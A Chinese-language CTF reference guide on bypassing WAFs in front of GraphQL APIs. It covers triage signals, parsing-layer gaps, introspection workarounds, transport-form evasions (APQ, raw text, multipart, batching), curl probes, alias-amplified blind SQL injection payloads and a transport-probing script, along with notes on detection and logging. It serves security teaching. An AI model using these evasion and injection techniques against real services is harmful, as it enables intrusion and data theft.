---
title: "CTF Web - GraphQL 查询层 WAF 绕过"
categories: ["web"]
topics:
  - "GraphQL 解析与执行模型"
  - "WAF 对 GraphQL body 的解析覆盖"
  - "别名批量与内省探测"
  - "变量注入与查询层规则"
  - "APQ 与批量传输形态"
  - "查询深度复杂度限制与日志"
signals:
  - "POST /graphql 返回 {\"errors\":[{\"message\":\"Cannot query field\"}]}"
  - "GET ?query={__typename} 返回 {\"data\":{\"__typename\":\"Query\"}}"
  - "返回 {\"errors\":[{\"message\":\"GraphQL introspection is not allowed\"}]}"
  - "返回 {\"errors\":[{\"message\":\"PersistedQueryNotFound\"}]}"
  - "错误含 Variable \"$id\" of type \"ID!\" used in position expecting type \"Int\""
  - "批量数组请求返回 JSON 数组而非单个对象"
  - "返回 {\"errors\":[{\"message\":\"query exceeds max depth\"}]}"
  - "响应头 Content-Type: application/json 且 4xx 仍带 errors[].extensions.code"
load_when: "目标是 GraphQL 接口、SQL/命令注入载荷在 HTTP 层被 WAF 拦住但查询层可能未被检查时加载：先确认传输形态与内省状态，再决定用别名批量、变量承载还是深度规避"
---

# CTF Web - GraphQL 查询层 WAF 绕过

> **适用版本**：GraphQL 规范 October 2021（及 draft）；graphql-js 16.x、Apollo Server 4.x / Apollo Router 1.x、graphql-yoga 3–5、gqlgen 0.17、Hasura 2.x；WAF 侧为 CRS 4.x 与主流云 WAF 的 JSON/GraphQL 规则。
> **最后更新**：2026-12-13
> **覆盖**：GraphQL 的语法与执行模型、WAF 在 body/传输层的检测覆盖差异、别名批量与内省探测、变量注入边界、APQ 与 multipart 等传输形态、深度/复杂度限制与检测侧日志字段。
> **参考**：见文末「参考来源」；规范行为以 spec.graphql.org 为准，各实现差异处已注明「实现相关」。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

GraphQL 的攻防焦点在**文本到执行**之间：WAF 看到的是一段 JSON（或一段裸文本），服务器看到的是抽象语法树。两者对同一字节流的理解差异，就是绕过空间。下表是响应与错误文本到判断的映射。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 任意路径返回 `{"errors":[{"message":"Cannot query field \"x\" on type \"Query\""}]}` | 端点存在且开启了字段校验（回显 schema 结构） | 用字段建议与 `__type` 逐类补全 |
| `GET ?query={__typename}` 返回 `{"data":{"__typename":"Query"}}` | GET 传输可用，`__typename` 未被拦 | 试 GET 承载完整查询，绕过只查 POST body 的规则 |
| `{"errors":[{"message":"GraphQL introspection is not allowed"}]}` | 内省被显式关闭（可能是中间件而非 WAF） | 转 `__type(name:)`、字段建议、字典爆破 |
| `PersistedQueryNotFound` | APQ 开启：只接受哈希，首次需先注册查询 | 先发一次带完整 `query` 的请求完成注册，再只发哈希 |
| `Variable "$id" of type "ID!" used in position expecting type "Int"` | schema 类型信息泄露，说明变量被强类型校验 | 按类型决定注入形态（Int 不能塞字符串） |
| 单个查询 200，100 个别名返回 200 但耗时线性增长 | 无别名/复杂度限制 | 用别名批量做盲注或爆破 |
| 返回 `query exceeds max depth` 或类似文本 | 有深度限制（graphql-depth-limit 一类） | 用 fragment 复用压缩深度，或拆成多次请求 |
| `Content-Type: application/graphql` 返回 200 | 服务端接受裸 GraphQL 文本 | 该形态常被 WAF 当纯文本，规则覆盖更低 |
| 顶层数组 `[{...},{...}]` 返回数组 | 实现支持请求批量（规范未定义，属扩展） | 把注入拆到多个 operation，规避单请求规则 |
| 响应 400 但 body 是 HTML 拦截页 | WAF 在 GraphQL 之前拦截，非 GraphQL 错误 | 转传输层变形（见「常见变体」第 4–8 条） |
| `errors[].extensions.code` 为 `GRAPHQL_VALIDATION_FAILED` | 请求到达了 GraphQL 引擎，未被 WAF 拦 | 说明当前形态可用，直接进注入测试 |

一个高频误判：把 `Cannot query field` 当成「被 WAF 拦了」。这实际是 graphql-js 的校验错误，说明请求**已经穿过 WAF 并到达引擎**，是好消息。真正的 WAF 拦截表现为 HTML 拦截页、`cf-mitigated`、或与 GraphQL 无关的 403。

## 核心知识点

### 从文本到 resolver：GraphQL 的执行模型

一次请求的生命周期是 `parse → validate → execute`。`parse` 产出 Document（含 OperationDefinition、FragmentDefinition）；`validate` 用 schema 校验字段、参数类型、fragment 循环、变量使用；`execute` 才逐字段调 resolver。

对绕过有意义的结构：

- **Operation**：`query`/`mutation`/`subscription` 三种；一个 Document 可含多个 operation，此时必须用 `operationName` 指定，否则报 `Must provide operation name if query contains multiple operations.`（graphql-js 文本，实现相关）。
- **Alias**：`a: user(id:1)` 让响应键变成 `a`，同名冲突被消除——这是单请求批量化的语法基础。
- **Fragment**：`fragment F on User { name }` + `...F` 复用选择集；`... on User { }` 是 inline fragment。fragment 不能直接或间接包含自身（校验期报 `Cannot spread fragment within itself`）。
- **Directive**：内置 `@include(if:)` / `@skip(if:)` 在**执行期**决定字段是否被解析，参数只能是变量或字面量，不能借它注入。
- **Variable**：`query($id: ID!) { user(id: $id) { name } }`，值放在独立的 `variables` JSON 里——这是与 WAF 检测面分离的关键。

响应恒为 `{data, errors}` 结构，`errors[]` 可带 `locations`、`path`、`extensions.code`。很多实现即使部分字段失败也返回 200，因此**状态码不能作为判定依据**，必须看 `errors` 内容。

### WAF 看到的 GraphQL：三层解析覆盖

| 层 | WAF 行为 | 可观察后果 | 绕过点 |
| --- | --- | --- | --- |
| 字节层 | 对原始 body 做正则 | `__schema` 明文命中，`\u005f\u005fschema` 不命中 | JSON Unicode 转义 |
| JSON 层 | 解析 JSON 后对 `query` 字符串做规则 | 转义被还原，关键字命中 | 把载荷挪到 `variables` |
| GraphQL 层 | 词法/语法分析后判定 | 结构等价才会被识别 | 需真正语义等价改写 |

大多数 WAF 停在第一或第二层。规范里两个「合法但反直觉」的语法正好用来打散关键字：

- **逗号可省略**：`,` 在 GraphQL 中是 insignificant token，`{a,b}` 与 `{a b}` 完全等价。
- **注释到行尾**：`#` 之后整行忽略，且注释可出现在 token 之间。
- **空白任意**：换行、制表符都是 insignificant，包括在字段名与参数之间。

因此 `__schema` 可以写成 `__sch\nema`？不能——token 内不能插空白，那会变成两个 name。**能拆的只有 token 之间**，例如 `query{__type(name:"User"){fields{name}}}` 可写成 `query {\n __type ( name : "User" ) {\n fields { name } } }`，语义不变但字节形态完全不同。这对字节层规则有效，对 JSON 层规则无效（JSON 解码后字符串仍是原文）。

### 别名批量与内省的绕过价值

别名批量是 GraphQL 最实用的「放大原语」：一个 HTTP 请求里写 100 个别名，就是 100 次独立 resolver 调用，而网关通常只按**请求数**限速。盲注场景下这意味着取 100 bit/请求，把需要几分钟的爆破压到几秒。

内省是 schema 获取的首选，被封后的替代顺序应为：

1. `__type(name: "User") { fields { name type { name } } }`——只查单个类型，比 `__schema` 更不显眼。
2. **字段建议**：故意写错字段名，graphql-js 会返回 `Did you mean "email", "id"?`，逐层拼出 schema。
3. **`__typename`** 探测联合类型与接口的实际类型。
4. 字典爆破：用常见字段名字典对 `query { <field> }` 做二分，靠 `Cannot query field` 与成功响应区分（这就是 clairvoyance 类工具的思路）。

检测侧关注的是「别名数量」与「introspection 字段出现在生产流量里」，而**不关注**别名本身是否恶意。所以把内省请求混在正常查询的别名里（`a: __typename`）比单独发一个 `__schema` 更隐蔽。

### 变量与查询层注入的边界

注入能否成立取决于 resolver 怎么用参数，而不是 GraphQL 语法：

```graphql
query($id: ID!) { user(id: $id) { name } }   # 变量在 variables 里，WAF 常不扫
```

- 若 resolver 是 `db.query("SELECT * FROM u WHERE id='" + args.id + "'")`，`$id` 就是注入点。
- 若 resolver 用了参数化查询，则查询层无注入，只能转向别处（批量、深度、字段级鉴权）。
- 类型系统会限制形态：`Int!` 拒绝 `1' OR 1=1`（变量解析阶段就 400，报 `Int cannot represent non-integer value`），此时必须找 `String`/`ID` 类型或**内联字面量**位置。
- 内联字面量写在 `query` 字符串里，会被第二层 WAF 扫到；变量写在 `variables` 里，只被第一层（字节层）扫到。两者是**不同的检测面**，测的时候要分开。

检测侧的判据不是「有没有单引号」，而是「resolver 是否把参数拼进 SQL」。可从错误文本反推：`You have an error in your SQL syntax` 出现在 `errors[].message` 里，说明异常没被吞，注入已到达数据库层。

### 传输形态：WAF 覆盖度的最大变量

| 形态 | 请求构造 | 规范/扩展 | WAF 覆盖常见度 | 备注 |
| --- | --- | --- | --- | --- |
| POST JSON | `{"query":"...","variables":{},"operationName":null}` | 事实标准 | 高 | 主流形态，规则最多 |
| POST 裸文本 | `Content-Type: application/graphql`，body 直接是 `query{...}` | 社区约定 | 中低 | 常被当纯文本放过 |
| GET | `?query=...&variables=...&operationName=...` | 实现相关 | 中 | 会被 CDN/代理日志完整记录 |
| APQ | `{"extensions":{"persistedQuery":{"version":1,"sha256Hash":"..."}}}` | Apollo 扩展 | 低 | body 里没有 query 文本，规则无从下手 |
| multipart | `operations` + `map` 字段（graphql-multipart-request-spec） | 社区规范 | 低 | 常用于文件上传，也可藏 query |
| 批量数组 | `[{"query":...},{"query":...}]` | 扩展，非规范 | 中 | 旧版 Apollo Server、graphql-yoga、自研网关支持 |

APQ 的利用要点：服务端首次收到哈希时返回 `PersistedQueryNotFound`，客户端随即发送「完整 query + 哈希」完成注册；此后只发哈希即可。对攻击者而言，**注册请求**是唯一会被内容规则看到的一次，之后的请求体里只有哈希——若 WAF 只做内容检测，注册成功后通道即建立。

### 检测侧：日志字段与限制项

- **Apollo Server**：访问日志通常含 `operationName`、`query` 的 SHA256、`variables`、`errors[].extensions.code`；`GRAPHQL_VALIDATION_FAILED` 与 `BAD_USER_INPUT` 的区别能区分「语法错」与「参数错」。
- **网关/APM**：`graphql.operation.name`、`graphql.document`（部分实现默认不采集，因体积大）、按 operation 的耗时直方图。
- **限制项**：深度限制（`graphql-depth-limit` 一类，常见阈值 5–10）、复杂度/成本分析（`graphql-cost-analysis`、Apollo 的 operation limits）、别名数量限制、introspection 白名单。命中时报错文本由库决定，**不要背固定文案**，用「响应里是否出现 depth/cost/complexity 字样」判断。
- **WAF 侧**：CRS 4.x 是否包含 GraphQL 专用规则组随版本变化，部署前用 `grep -ril graphql rules/` 确认；云 WAF 的 GraphQL 支持多为「JSON body 深度检测 + 关键字」，对变量与 APQ 覆盖弱。

## 攻击链与解题流程

### Step 1 端点与传输形态发现
**目的**：确认端点、可用方法、`Content-Type` 宽容度，以及是否支持 GET/裸文本/批量——这些决定了后面所有载荷的投放位置。
**命令**：

```bash
B='http://T'
for p in /graphql /api/graphql /v1/graphql /query /gql; do
  code=$(curl -sS -o /tmp/g -w '%{http_code}' -X POST "$B$p" \
    -H 'Content-Type: application/json' --data '{"query":"{__typename}"}')
  echo "$p -> $code $(head -c 120 /tmp/g)"
done
# 裸文本与 GET 两种形态
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/graphql' --data '{__typename}'
curl -sS -G "$B/graphql" --data-urlencode 'query={__typename}'
```

**失败分支**：若所有路径 404 但首页 JS 里出现 `/graphql` 字样，从打包产物里 grep 端点；若返回 405 且 `Allow: POST`，说明 GET 被禁，转 POST 变形；若全部返回 HTML 拦截页，说明 WAF 在路由前拦截，改测 header/路径归一化。

### Step 2 schema 获取：从内省到字段建议
**目的**：拿到类型与字段名，否则后续注入无处落脚。
**命令**：

```bash
# 1) 标准内省（可能被拦）
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"{__schema{types{name fields{name}}}}"}' | jq -c '.errors // .data.__schema.types[0:3]'
# 2) 单类型内省
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"{__type(name:\"User\"){fields{name type{name kind}}}}"}' | jq .
# 3) 字段建议：故意写错，读 Did you mean
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"{usr{id}}"}' | jq -r '.errors[].message'
```

**失败分支**：若 `__type` 也被拦，改用 `__typename` 逐字段探测；若连字段建议都被关（`Cannot query field "usr"` 无建议），跑字典爆破，注意每次只发一个字段以减少被限速的概率。

### Step 3 构造能穿过 WAF 的查询
**目的**：在不改变语义的前提下，让请求在 WAF 的解析层「看起来正常」。
**命令**：

```bash
# 同一查询的三种形态：紧凑 / 打散 / 变量承载
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"query{user(id:1){name}}"}' -o /dev/null -w 'compact %{http_code}\n'
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"query {\n  user ( id : 1 ) {\n    name\n  }\n}"}' -o /dev/null -w 'spaced  %{http_code}\n'
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"query($i:ID!){user(id:$i){name}}","variables":{"i":"1"}}' -o /dev/null -w 'vars    %{http_code}\n'
```

**失败分支**：若三种都 403 且拦截页是 JSON 而非 HTML，说明 WAF 做了 GraphQL 语法解析，进入语义等价改写；若只有 `vars` 通过，说明规则只扫 `query` 字符串，后续所有载荷都放 `variables`。

### Step 4 把注入推到 resolver
**目的**：确定注入面在「变量值」还是「内联字面量」，并按类型约束构造。
**命令**：

```bash
# 变量承载：先确认类型（ID/String 才有注入空间）
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"query($i:ID!){user(id:$i){name}}","variables":{"i":"1"}}' | jq -c .
# 内联字面量：若变量被强类型拒绝，改在 query 里写字面量
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"{user(id:\"1\"){name}}"}' | jq -c .
# 报错型：观察 SQL 语法错误是否回显到 errors[].message
curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data '{"query":"{user(id:\"1\u0027\"){name}}"}' | jq -r '.errors[].message'
```

**失败分支**：若 `errors[].message` 恒为 `Internal server error`，说明异常被吞，转盲注（时间或布尔）；若 `Int!` 拒绝一切字符串，找同语义的 `String` 参数（`search`、`filter`、`where`）作为入口。

### Step 5 批量取数与验证
**目的**：用别名把盲注放大，并验证结果不是误报。
**命令**：

```bash
# 生成 64 个别名，每个对应一个字符的布尔判定
python3 - <<'PY' > q.json
import json
pos = range(1, 65)
al = " ".join(f'a{i}: user(id:"1 AND ASCII(SUBSTR((SELECT flag FROM f),{i},1))>64"){{name}}' for i in pos)
print(json.dumps({"query": "query{" + al + "}"}))
PY
time curl -sS -X POST "$B/graphql" -H 'Content-Type: application/json' \
  --data @q.json | jq -c '.data' | head -c 400
```

**失败分支**：若返回 `errors: "too many aliases"` 或直接 413，降到 16–32 个/请求；若耗时线性爆炸导致超时，改「一次只取 1 bit + 多次请求」，并随机化间隔避开速率层。

## 常见变体与绕过

1. **别名批量**（`a0:`…`a99:`）→ 适用：无别名数量限制、按请求数限速 → 与主线差异：不改变单次检测结果，只提高单位时间的信息量。
2. **fragment 复用**（`fragment F on User{...}` + `...F`）→ 适用：有深度限制 → 差异：把重复选择集压成引用，降低 depth 计数，同时让文本形态变化。
3. **JSON Unicode 转义**（`\u005f\u005fschema`、`\u0027`）→ 适用：WAF 在字节层匹配 → 差异：JSON 解码后语义不变，但原始字节不含敏感 token。
4. **裸文本传输**（`Content-Type: application/graphql`）→ 适用：WAF 只解析 JSON → 差异：把请求变成「非 JSON」，规则不匹配而框架仍解析。
5. **GET 承载**（`?query=...`）→ 适用：规则只查 POST body → 差异：检测面从 body 换到 URL，注意会被访问日志完整记录（反而利于蓝队）。
6. **APQ 哈希**（`extensions.persistedQuery.sha256Hash`）→ 适用：服务端开启 APQ → 差异：注册后 body 里没有 query 文本，内容规则失效。
7. **multipart 规范**（`operations` + `map`）→ 适用：支持 graphql-multipart-request-spec → 差异：query 藏在 multipart 字段里，WAF 的 JSON 解析器看不到。
8. **顶层数组批量**（`[{...},{...}]`）→ 适用：旧版 Apollo Server / graphql-yoga / 自研网关 → 差异：一条 HTTP 多个 operation，单请求规则只覆盖第一个。
9. **多 operation + `operationName`** → 适用：网关只检查第一个 operation → 差异：把良性查询放前面，恶意查询靠 `operationName` 选中。
10. **字段建议探测**（故意写错字段）→ 适用：内省关闭但校验错误回显 → 差异：不触发 introspection 规则，逐字符还原 schema。
11. **指令控制响应形状**（`@include(if: $v)`）→ 适用：需要让日志/响应看起来正常 → 差异：不改变注入，只改变返回字段，用于降低告警权重。
12. **注释与逗号**（`#` 到行尾、省略 `,`）→ 适用：字节层规则 → 差异：规范内的合法写法，不引入任何非法 token。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `graphw00f` | 指纹识别 GraphQL 引擎（Apollo/Hasura/gqlgen 等） | `-d -f`、`-t` 目标 URL |
| `graphql-cop` | 一次性跑常见误配（内省、批量、深度） | `-t http://T/graphql`、`-o json` |
| `clairvoyance` | 内省关闭时靠字段建议还原 schema | `-u`、`-w wordlist`、`--no-color` |
| `InQL`（Burp 扩展） | 从流量生成查询与扫描模板 | 扫描器面板、`Generate queries` |
| `BatchQL` | 批量查询与别名放大测试 | `--query`、`--batch-size` |
| `Altair` / `GraphiQL` | 手工构造与格式化查询 | 变量面板、headers 面板 |
| `curl` | 精确控制 `Content-Type` 与 body 形态 | `-H`、`--data`、`-G --data-urlencode` |
| `jq` | 解析 `errors[]` 与 `data` 差异 | `-c`、`-r '.errors[].message'` |
| `ffuf` | 端点/字段字典爆破 | `-mc all -fs`（按响应大小过滤） |
| `nuclei` | 批量误配模板 | `-t graphql/`、`-rl 20` |
| `graphql-core`（Python） | 本地构造合法 AST 做对照 | `build_schema`、`parse`、`validate` |
| `mitmproxy` | 观察网关对多 operation 的处理 | `-w`、`--set http2=true` |

可复制的传输形态探测器：对同一语义查询依次尝试 6 种形态，输出状态码、响应字节数与是否含 `data`，用于判断 WAF 覆盖到哪一层。

```python
#!/usr/bin/env python3
# gql_transport_probe.py —— 六种传输形态的通过性对比（仅用于授权测试）
# 用法: python3 gql_transport_probe.py --url http://T/graphql
import argparse, hashlib, json
import requests

Q = "query{__typename}"          # 最小合法查询，语义固定，便于比较

def probes(url: str) -> list:
    """构造 6 种形态：标准 JSON / 裸文本 / GET / 变量 / APQ 注册 / 顶层数组"""
    j = {"query": Q, "variables": {}, "operationName": None}
    h = {"Content-Type": "application/json"}
    return [
        ("json",      dict(method="post", headers=h, data=json.dumps(j))),
        ("raw",       dict(method="post", headers={"Content-Type": "application/graphql"},
                           data=Q.encode())),
        ("get",       dict(method="get", params={"query": Q})),
        ("vars",      dict(method="post", headers=h, data=json.dumps(
                           {"query": "query($v:String){__typename}", "variables": {"v": "1"}}))),
        # APQ 首次必然 miss，服务端返回 PersistedQueryNotFound 即说明 APQ 开启
        ("apq",       dict(method="post", headers=h, data=json.dumps(
                           {"extensions": {"persistedQuery": {
                               "version": 1,
                               "sha256Hash": hashlib.sha256(Q.encode()).hexdigest()}}}))),
        ("batch",     dict(method="post", headers=h, data=json.dumps([j, j]))),
    ]

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--timeout", type=float, default=10)
    a = ap.parse_args()

    rows = []
    for name, kw in probes(a.url):
        try:
            r = requests.request(url=a.url, timeout=a.timeout, **kw)
        except requests.RequestException as e:
            rows.append((name, "ERR", 0, str(e)[:40])); continue
        body = r.text
        has_data = '"data"' in body
        err = ""
        try:
            err = (json.loads(body).get("errors") or [{}])[0].get("message", "")[:40]
        except Exception:
            pass
        rows.append((name, r.status_code, len(body), "data" if has_data else err))

    # 输出：形态 / 状态码 / 长度 / 是否返回 data 或首个错误
    print(f"{'form':10} {'code':>5} {'len':>7}  note")
    for row in rows:
        print(f"{row[0]:10} {str(row[1]):>5} {row[2]:>7}  {row[3]}")

    # 判读：只有某形态返回 data = 该形态是通道；全部返回 HTML = WAF 在路由前拦截
    open("gql_forms.txt", "w", encoding="utf-8").write(
        "\n".join(f"{a}\t{b}\t{c}\t{d}" for a, b, c, d in rows))

if __name__ == "__main__":
    main()
```

读数方法：`json` 与 `raw` 都能返回 `data` → WAF 只做轻度 JSON 检测，优先用 `raw`；只有 `get` 通过 → 规则只扫 POST；`apq` 返回 `PersistedQueryNotFound` → 可用 APQ 通道；`batch` 返回数组 → 可做请求级放大。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 GraphQL 校验错误当 WAF 拦截 | 看到 `Cannot query field` 就放弃 | 检查响应是否为标准 `{"errors":[...]}` JSON，且无 `cf-mitigated` |
| 用状态码判断成败 | 部分字段失败仍返回 200 | 只解析 `errors[]`，`data` 为 null 也算失败 |
| 在 token 内插空白拆关键字 | `__sch ema` 变成两个 name，直接报语法错 | 本地 `graphql-core` 跑 `parse()` 验证合法性 |
| 以为变量一定不被检测 | 某些 WAF 也解析 `variables` | 同一载荷分别放 `query` 与 `variables` 对比状态码 |
| 忽略类型约束 | `Int!` 塞字符串直接 400，误判为被拦 | 读 `Int cannot represent non-integer value` 类错误 |
| APQ 首次就发哈希 | 永远 `PersistedQueryNotFound` | 先发完整 query 注册，再发哈希 |
| 批量数组无脑上 100 个 | `413` 或网关直接断连 | 从 8 个起测，按响应逐步加，观察长度阈值 |
| 深度限制用 fragment 硬压 | 循环 fragment 被校验拒绝 | `Cannot spread fragment within itself` 即非法，改用并列字段 |

## 进阶方向

1. **规范细节**：读 October 2021 规范的「Language」章节，吃透 insignificant token（逗号、注释、空白）与 block string 的边界，这是所有文本层变形的依据。
2. **实现差异**：对比 graphql-js、gqlgen、Hasura 对 introspection 关闭、批量、深度限制的实现方式，找出「一个实现放行、另一个拒绝」的形态。
3. **APQ 与持久化查询**：读 Apollo 的 APQ 文档与 Router 的 persisted query manifest，理解哈希校验为何成为绕过面，以及服务端如何做白名单收敛。
4. **复杂度攻击**：研究 depth limit 与 cost analysis 的计费模型，构造「深度低但成本高」的查询（宽选择集 + 嵌套列表），这是查询层 DoS 的正路。
5. **检测工程**：把「别名数 / 深度 / 内省字段 / operationName 缺失」做成日志指标，比逐条规则更稳，也是蓝队视角的复盘入口。

## 参考来源

- [GraphQL 规范（October 2021）](https://spec.graphql.org/October2021/) （访问于 2026-12-13）
- [GraphQL 官方学习文档](https://graphql.org/learn/) （访问于 2026-12-13）
- [OWASP GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html) （访问于 2026-12-13）
- [graphw00f - GraphQL 引擎指纹](https://github.com/dolevf/graphw00f) （访问于 2026-12-13）
- [graphql-cop - GraphQL 误配扫描](https://github.com/dolevf/graphql-cop) （访问于 2026-12-13）
- [clairvoyance - 内省关闭时的 schema 还原](https://github.com/nikitastupin/clairvoyance) （访问于 2026-12-13）
- [BatchQL - 批量查询测试](https://github.com/assetnote/batchql) （访问于 2026-12-13）
- [Apollo - Automatic Persisted Queries](https://www.apollographql.com/docs/apollo-server/performance/apq/) （访问于 2026-12-13）
